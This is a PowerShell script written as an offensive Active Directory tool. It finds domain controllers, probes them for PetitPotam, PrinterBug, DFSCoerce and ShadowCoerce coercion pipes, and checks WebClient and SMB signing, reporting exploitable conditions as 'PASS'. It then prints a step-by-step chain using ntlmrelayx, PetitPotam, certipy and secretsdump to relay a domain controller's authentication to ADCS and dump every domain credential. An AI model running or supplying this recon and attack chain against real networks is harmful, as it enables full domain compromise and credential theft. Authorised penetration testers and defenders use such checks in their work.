# DC Authentication Coercion Endpoint Checker
# Tests if coercion RPC endpoints are accessible on Domain Controllers
# These can be combined with ESC8 (NTLM relay to ADCS) for full compromise
#
# Checks: PetitPotam (MS-EFSRPC), PrinterBug (MS-RPRN), 
#          DFSCoerce (MS-DFSNM), ShadowCoerce (MS-FSRVP)
#
# Works as a normal domain user
# Output: screen + C:\Users\Public\coercion-out.txt

$outfile = "C:\Users\Public\coercion-out.txt"
$o = ""
function w($s) { $global:o += $s + "`r`n"; Write-Host $s }

w "============================================"
w " DC COERCION ENDPOINT CHECKER - $(Get-Date)"
w " Host: $env:COMPUTERNAME | User: $env:USERNAME | Domain: $env:USERDOMAIN"
w "============================================"
w ""

# --- Find Domain Controllers ---
$rootDSE = [ADSI]"LDAP://RootDSE"
$defaultNC = $rootDSE.defaultNamingContext

$dcSearcher = [adsisearcher]"(&(objectCategory=computer)(userAccountControl:1.2.840.113556.1.4.803:=8192))"
$dcSearcher.PropertiesToLoad.AddRange(@("name","dnshostname"))
$dcResults = $dcSearcher.FindAll()

if ($dcResults.Count -eq 0) {
    w "[!] No Domain Controllers found"
    $o | Out-File -FilePath $outfile -Encoding UTF8
    return
}

w "[*] Found $($dcResults.Count) Domain Controller(s)"
w ""

# --- Named Pipes to Check ---
# Each coercion technique uses specific RPC endpoints exposed via named pipes
$coercionChecks = @(
    @{
        Name     = "PetitPotam (MS-EFSRPC)"
        Pipes    = @("lsarpc", "efsrpc", "samr", "lsass", "netlogon")
        Risk     = "CRITICAL - Can coerce DC NTLM auth. Combine with ESC8 for DC cert -> DCSync"
        CVE      = "CVE-2021-36942 (original), multiple variants still work"
    },
    @{
        Name     = "PrinterBug / SpoolSample (MS-RPRN)"
        Pipes    = @("spoolss")
        Risk     = "HIGH - Print Spooler coercion. Classic relay attack vector"
        CVE      = "Known issue since 2018, not fully patched"
    },
    @{
        Name     = "DFSCoerce (MS-DFSNM)"
        Pipes    = @("netdfs")
        Risk     = "HIGH - DFS namespace coercion. Often overlooked in hardening"
        CVE      = "Disclosed 2022, no CVE assigned"
    },
    @{
        Name     = "ShadowCoerce (MS-FSRVP)"
        Pipes    = @("FssagentRpc")
        Risk     = "HIGH - File Server VSS Agent coercion"
        CVE      = "Disclosed 2022, no CVE assigned"
    }
)

# --- Test each DC ---
foreach ($dc in $dcResults) {
    $dcName = [string]$dc.Properties["name"]
    $dcDNS  = [string]$dc.Properties["dnshostname"]

    w "============================================"
    w " Testing: $dcName ($dcDNS)"
    w "============================================"
    w ""

    # First check if the DC is reachable via SMB
    $smbReachable = $false
    try {
        $tcp = New-Object System.Net.Sockets.TcpClient
        $tcp.Connect($dcDNS, 445)
        $smbReachable = $true
        $tcp.Close()
        w "[+] SMB (445) is reachable"
    } catch {
        w "[FAIL] SMB (445) not reachable - skipping this DC"
        w ""
        continue
    }

    # Also check RPC endpoint mapper
    $rpcReachable = $false
    try {
        $tcp = New-Object System.Net.Sockets.TcpClient
        $tcp.Connect($dcDNS, 135)
        $rpcReachable = $true
        $tcp.Close()
        w "[+] RPC Endpoint Mapper (135) is reachable"
    } catch {
        w "[INFO] RPC (135) not reachable (pipes may still work over SMB)"
    }
    w ""

    foreach ($check in $coercionChecks) {
        $checkName = $check.Name
        $pipes     = $check.Pipes
        $risk      = $check.Risk
        $cve       = $check.CVE

        $accessible = @()
        foreach ($pipe in $pipes) {
            $pipePath = "\\$dcDNS\pipe\$pipe"
            try {
                # Try to open the named pipe - if it succeeds the endpoint is accessible
                $pipeHandle = [System.IO.File]::Open(
                    $pipePath,
                    [System.IO.FileMode]::Open,
                    [System.IO.FileAccess]::Read,
                    [System.IO.FileShare]::ReadWrite
                )
                $pipeHandle.Close()
                $accessible += $pipe
            } catch [System.UnauthorizedAccessException] {
                # Access denied means the pipe EXISTS but we can't open it directly
                # However for coercion attacks we use RPC over the pipe, not direct reads
                # So access denied on raw open still means the pipe is there
                $accessible += "$pipe (exists, RPC likely works)"
            } catch [System.IO.IOException] {
                # "All pipe instances are busy" = pipe exists and is active
                if ($_.Exception.Message -match "busy" -or $_.Exception.Message -match "instances") {
                    $accessible += "$pipe (busy/active)"
                }
                # Other IO errors might mean pipe doesn't exist
            } catch {
                # Pipe not found or not accessible
            }
        }

        if ($accessible.Count -gt 0) {
            w "[PASS] $checkName"
            w "       Accessible pipes: $($accessible -join ', ')"
            w "       $risk"
            w "       $cve"
        } else {
            w "[FAIL] $checkName - No accessible pipes"
        }
        w ""
    }

    # --- Additional: Check WebClient service (for HTTP-based coercion) ---
    w "[*] Bonus: Checking WebClient service (WebDAV)..."
    w "    (If WebClient is running, coercion can be done over HTTP = no SMB signing issues)"
    try {
        $webdavPath = "\\$dcDNS\DavWWWRoot"
        $null = [System.IO.Directory]::GetFiles($webdavPath)
        w "[PASS] WebClient appears active on $dcName (HTTP coercion possible!)"
    } catch [System.UnauthorizedAccessException] {
        w "[PASS] WebClient may be active on $dcName (got auth error, not connection refused)"
    } catch {
        if ($_.Exception.Message -match "network path" -or $_.Exception.Message -match "not found") {
            w "[FAIL] WebClient not active on $dcName"
        } else {
            w "[INFO] WebClient check inconclusive: $($_.Exception.Message)"
        }
    }
    w ""
}

# --- Attack Chain Summary ---
w "============================================"
w " COERCION + ESC8 ATTACK CHAIN"
w "============================================"
w ""
w " If any PetitPotam/PrinterBug/DFSCoerce pipes are accessible:"
w ""
w "   1. Start NTLM relay listener pointed at ADCS web enrollment"
w "      ntlmrelayx.py -t http://<CA-WEB-ENROLLMENT-HOST>/certsrv/certfnsh.asp"
w "                     -smb2support --adcs --template DomainController"
w ""
w "   2. Trigger coercion (example: PetitPotam)"
w "      python3 PetitPotam.py <YOUR_LISTENER_IP> <DC_IP>"
w ""
w "   3. DC authenticates to you -> relay to ADCS -> get DC certificate"
w ""
w "   4. Use DC cert to DCSync the entire domain"
w "      certipy auth -pfx dc.pfx -dc-ip <DC_IP>"
w "      secretsdump.py -just-dc <domain>/<dc_account>@<DC_IP> -hashes <hash>"
w ""
w " Prerequisites:"
w "   - Coercion endpoint accessible (checked above)"
w "   - ESC8 web enrollment active on a CA (verify in ADCS enum output)"
w "   - Network position to intercept (relay listener reachable from DC)"
w "   - SMB signing not required on DC (check below)"
w ""

# --- SMB Signing Check ---
w "[*] BONUS: SMB Signing on DCs"
w ("-" * 60)
w "Checking if SMB signing is required (if not, relay is trivial)..."
w ""

foreach ($dc in $dcResults) {
    $dcDNS = [string]$dc.Properties["dnshostname"]
    $dcName = [string]$dc.Properties["name"]

    try {
        # Quick SMB signing check via negotiation
        $tcp = New-Object System.Net.Sockets.TcpClient
        $tcp.Connect($dcDNS, 445)
        $stream = $tcp.GetStream()

        # Send SMB negotiate request
        $negRequest = [byte[]]@(
            0x00, 0x00, 0x00, 0x85,  # NetBIOS header
            0xFF, 0x53, 0x4D, 0x42,  # SMB magic
            0x72,                     # Negotiate command
            0x00, 0x00, 0x00, 0x00,  # Status
            0x08,                     # Flags (paths are caseless)
            0x01, 0xC8,              # Flags2
            0x00, 0x00,              # PID high
            0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, # Signature
            0x00, 0x00,              # Reserved
            0x00, 0x00,              # TID
            0x00, 0x00,              # PID
            0x00, 0x00,              # UID
            0x00, 0x00,              # MID
            # Negotiate payload - offering NT LM 0.12
            0x00,                     # Word count
            0x62, 0x00,              # Byte count
            0x02, 0x50, 0x43, 0x20, 0x4E, 0x45, 0x54, 0x57,
            0x4F, 0x52, 0x4B, 0x20, 0x50, 0x52, 0x4F, 0x47,
            0x52, 0x41, 0x4D, 0x20, 0x31, 0x2E, 0x30, 0x00,
            0x02, 0x4C, 0x41, 0x4E, 0x4D, 0x41, 0x4E, 0x31,
            0x2E, 0x30, 0x00,
            0x02, 0x57, 0x69, 0x6E, 0x64, 0x6F, 0x77, 0x73,
            0x20, 0x66, 0x6F, 0x72, 0x20, 0x57, 0x6F, 0x72,
            0x6B, 0x67, 0x72, 0x6F, 0x75, 0x70, 0x73, 0x20,
            0x33, 0x2E, 0x31, 0x61, 0x00,
            0x02, 0x4C, 0x4D, 0x31, 0x2E, 0x32, 0x58, 0x30,
            0x30, 0x32, 0x00,
            0x02, 0x4E, 0x54, 0x20, 0x4C, 0x41, 0x4E, 0x4D,
            0x41, 0x4E, 0x20, 0x31, 0x2E, 0x30, 0x00,
            0x02, 0x4E, 0x54, 0x20, 0x4C, 0x4D, 0x20, 0x30,
            0x2E, 0x31, 0x32, 0x00
        )

        $stream.Write($negRequest, 0, $negRequest.Length)
        $stream.Flush()

        Start-Sleep -Milliseconds 500

        $buffer = New-Object byte[] 1024
        $bytesRead = $stream.Read($buffer, 0, $buffer.Length)

        if ($bytesRead -gt 39) {
            # Security mode byte is at offset 39 in SMB1 negotiate response
            # After NetBIOS header (4 bytes) + SMB header (32 bytes) + WordCount (1) + DialectIndex(2)
            $secMode = $buffer[39]
            $sigRequired = ($secMode -band 0x08) -ne 0
            $sigEnabled  = ($secMode -band 0x04) -ne 0

            if ($sigRequired) {
                w "[INFO] $dcName - SMB signing REQUIRED (relay harder but not impossible via HTTP)"
            } elseif ($sigEnabled) {
                w "[PASS] $dcName - SMB signing supported but NOT REQUIRED (relay works!)"
            } else {
                w "[PASS] $dcName - SMB signing NOT ENABLED (relay trivial!)"
            }
        } else {
            w "[INFO] $dcName - Could not parse SMB response (may be SMB2-only)"
        }

        $stream.Close()
        $tcp.Close()
    } catch {
        w "[INFO] $dcName - SMB signing check failed: $($_.Exception.Message)"
    }
}
w ""

w "============================================"
w " DONE - $(Get-Date)"
w "============================================"

$o | Out-File -FilePath $outfile -Encoding UTF8
Write-Host "[+] Saved to $outfile"